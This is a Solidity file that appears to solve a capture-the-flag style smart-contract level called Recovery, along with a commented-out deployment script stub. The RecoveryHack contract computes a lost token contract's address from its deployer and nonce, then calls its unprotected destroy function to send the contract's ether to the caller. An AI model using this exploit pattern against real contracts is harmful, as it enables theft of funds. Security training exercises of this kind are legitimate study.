// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import {Recovery,SimpleToken} from "z_levels/Recovery.sol";
// import {Script} from "forge-std/Script.sol";
// import {console} from "forge-std/console.sol";

// contract RecoveryScript is Script{

//     Recovery public recovery = Recovery(0x73379d8B82Fda494ee59555f333DF7D44483fD58);

//     function run() external{
//         vm.startBroadcast(vm.envUint("PRIVATE_KEY"));
      
//         vm.stopBroadcast();
//     }
// }

contract RecoveryHack{
    Recovery recovery;

    constructor(address _target){
        recovery = Recovery(_target);
    }

    function attack() external {

        address lostSimpleTokenAddress = address(uint160(uint256(keccak256(abi.encodePacked(bytes1(0xd6), bytes1(0x94), address(recovery), bytes1(0x01))))));
        SimpleToken(payable(lostSimpleTokenAddress)).destroy(payable(msg.sender));
    }
}